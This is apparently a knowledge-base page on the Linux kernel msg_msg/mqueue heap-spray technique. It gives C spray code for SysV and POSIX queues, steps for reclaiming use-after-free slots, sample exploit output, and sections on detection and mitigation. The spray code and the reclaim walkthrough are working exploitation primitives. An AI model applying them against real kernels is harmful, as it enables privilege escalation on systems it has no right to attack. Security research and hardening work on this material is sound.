# mqueue object spray

> Send POSIX message-queue messages of a chosen length to make the kernel allocate attacker-sized, attacker-filled `struct msg_msg` (and `posix_msg_tree_node`) objects that persist until received — a controllable heap-spray and UAF-reclaim primitive.

## Mechanism

POSIX message queues (`mq_open`/`mq_timedsend`/`mq_timedreceive`) and System V queues (`msgsnd`/`msgrcv`) both back a queued message with the same kernel object, `struct msg_msg`, plus optional overflow segments. The message length is fully attacker-chosen, so the *size class* of the allocation is chosen too; the message body is attacker-chosen, so the *contents* are too; and the object lives in the kernel until the message is explicitly dequeued. Those three properties are exactly what a heap spray needs.

!!! note
    The header object is laid out as:

    ```c
    struct msg_msg {
        struct list_head m_list;   /* next / prev */
        long             m_type;
        size_t           m_ts;     /* message text size */
        struct msg_msgseg *next;   /* overflow segment chain */
        void            *security;
        /* payload bytes follow inline */
    };
    ```

    On send, `load_msg()` / `alloc_msg()` splits the payload: the header chunk holds up to `DATALEN_MSG = PAGE_SIZE - sizeof(struct msg_msg)` bytes inline, and the remainder spills into a chain of `struct msg_msgseg` nodes each holding `DATALEN_SEG = PAGE_SIZE - sizeof(struct msg_msgseg)` bytes. The header allocation size is `sizeof(struct msg_msg) + min(msg_len, DATALEN_MSG)`, so:

    - a short message lands the `msg_msg` header in a small `kmalloc-*` cache (e.g. `kmalloc-64`, `kmalloc-96`, ... up to `kmalloc-4k`);
    - a large message forces a `kmalloc-4k` header plus one or more order-0 segment chunks.

    The attacker thus **dials the target cache** by picking `msg_len`. The body bytes are written verbatim *after* the header fields, so spraying lets you place chosen 4-byte/8-byte patterns at chosen offsets inside the freed-then-reused slot — ideal for overwriting a dangling object's fields (see [refcount-imbalance-uaf](refcount-imbalance-uaf.md), [mq-notify-netlink-sock-double-sock-put-uaf](mq-notify-netlink-sock-double-sock-put-uaf.md)). Because the message is not copied out until `msgrcv`/`mq_timedreceive`, the spray is **persistent and individually freeable**: you control both allocation and the exact moment of free. POSIX `mqueue` additionally allocates a `struct posix_msg_tree_node` (containing an `rb_node`) in `kmalloc-64` per priority level, giving a second, fixed-size spray object. Contrast with [sk-buff-spray](sk-buff-spray.md) and [setxattr-userfaultfd-universal-heap-spray](setxattr-userfaultfd-universal-heap-spray.md), which trade off persistence vs. content control differently.

    !!! warning
        `msg_msg` carries a `security` pointer and `next` pointer at fixed offsets; if your spray content collides with those when the object is interpreted as a *real* `msg_msg` (e.g. you later `msgrcv` it), a bogus `next`/`security` can crash or leak. When using `msg_msg` purely to overlay a *different* victim type, that doesn't matter; when reusing it as a `msg_msg` for arbitrary read (the corCTF technique), the field layout is load-bearing.

## Walkthrough

System V variant (simplest to drive). Pick a size that lands in the target cache, then spray.

```c
#include <sys/ipc.h>
#include <sys/msg.h>
#include <string.h>

struct spray { long mtype; char buf[N]; };  /* N tunes the kmalloc class */

int qid[512];

void spray(int count, int n, char fill) {
    struct spray *m = malloc(sizeof(long) + n);
    m->mtype = 1;
    memset(m->buf, fill, n);                 /* attacker-controlled contents */
    for (int i = 0; i < count; i++) {
        qid[i] = msgget(IPC_PRIVATE, 0644 | IPC_CREAT);
        /* MSG_COPY-free send: object stays resident until msgrcv */
        msgsnd(qid[i], m, n, 0);
    }
}
```

Choose `n` so that `sizeof(struct msg_msg) + n` falls in the cache you want. For `kmalloc-96`, on a 64-bit kernel `sizeof(struct msg_msg)` is 0x30, so `n` around 0x30–0x60 keeps the header in `kmalloc-96`.

POSIX `mqueue` variant (also allocates the `kmalloc-64` tree node):

```c
#include <mqueue.h>
#include <fcntl.h>

struct mq_attr attr = { .mq_maxmsg = 10, .mq_msgsize = 0x60 };
mqd_t mq = mq_open("/spray", O_CREAT | O_RDWR, 0644, &attr);

char body[0x60];
memset(body, 0x41, sizeof(body));
for (int prio = 0; prio < 8; prio++)
    mq_timedsend(mq, body, sizeof(body), prio, NULL);  /* msg_msg + posix_msg_tree_node */
```

Typical use against a UAF:

1. Free the victim object (the bug) so its slab slot is on the freelist.
2. Immediately `spray()` messages whose header size matches the victim's cache; one of them reclaims the dangling slot, and its body lands at the victim's address.
3. Drive the dangling reference; reads/writes now hit your sprayed bytes.
4. Free only the messages you must (via `msgrcv`/`mq_timedreceive`) to release or re-shape memory deterministically.

```console
$ ./poc
[*] sprayed 256 msg_msg objects of size 0x60 (kmalloc-96)
[*] dangling object now overlaps spray slot @ ffff8881...
[+] arbitrary read primitive established
```

!!! warning
    Spraying is bounded by resource limits: `RLIMIT_MSGQUEUE`, `/proc/sys/kernel/msgmax` (default 8192 — caps a single SysV message), `msgmnb`, and the per-queue `mq_maxmsg`/`mq_msgsize`. Exhausting them returns `EAGAIN`/`ENOMEM` mid-spray. Account for the queue header allocations themselves perturbing the slab before the messages land.

## Detection

- Sudden bursts of `msgsnd`/`mq_timedsend` with no matching `msgrcv` — i.e. messages being *held* rather than passed — from an unprivileged process are a spray signature.
- High `msg_msg` / `kmalloc-*` slab occupancy attributable to one task, visible via `/proc/slabinfo` deltas or BPF on `alloc_msg`/`load_msg`.
- KASAN catches the overlay when the dangling object and the sprayed `msg_msg` disagree on type.

## Mitigation

- `CONFIG_SLAB_FREELIST_RANDOM` and `init_on_alloc`/`init_on_free` reduce determinism and zero reused slots, blunting reliable reclaim.
- Dedicated/randomised caches (`CONFIG_RANDOM_KMALLOC_CACHES`, `kmalloc-cg-*` for cgroup-accounted allocations) separate `msg_msg` from many victims, pushing attackers toward [cross-cache-attack](cross-cache-attack.md).
- Per-user `RLIMIT_MSGQUEUE` and tightened `msgmax`/`msgmnb`/`mqueue` sysctls cap spray volume.

## References

- [corCTF 2021 Fire of Salvation Writeup — utilizing msg_msg objects (Will's Root)](https://www.willsroot.io/2021/08/corctf-2021-fire-of-salvation-writeup.html)
- [Linux Kernel Exploit (CVE-2022-32250) with mqueue (Theori)](https://theori.io/blog/linux-kernel-exploit-cve-2022-32250-with-mqueue)
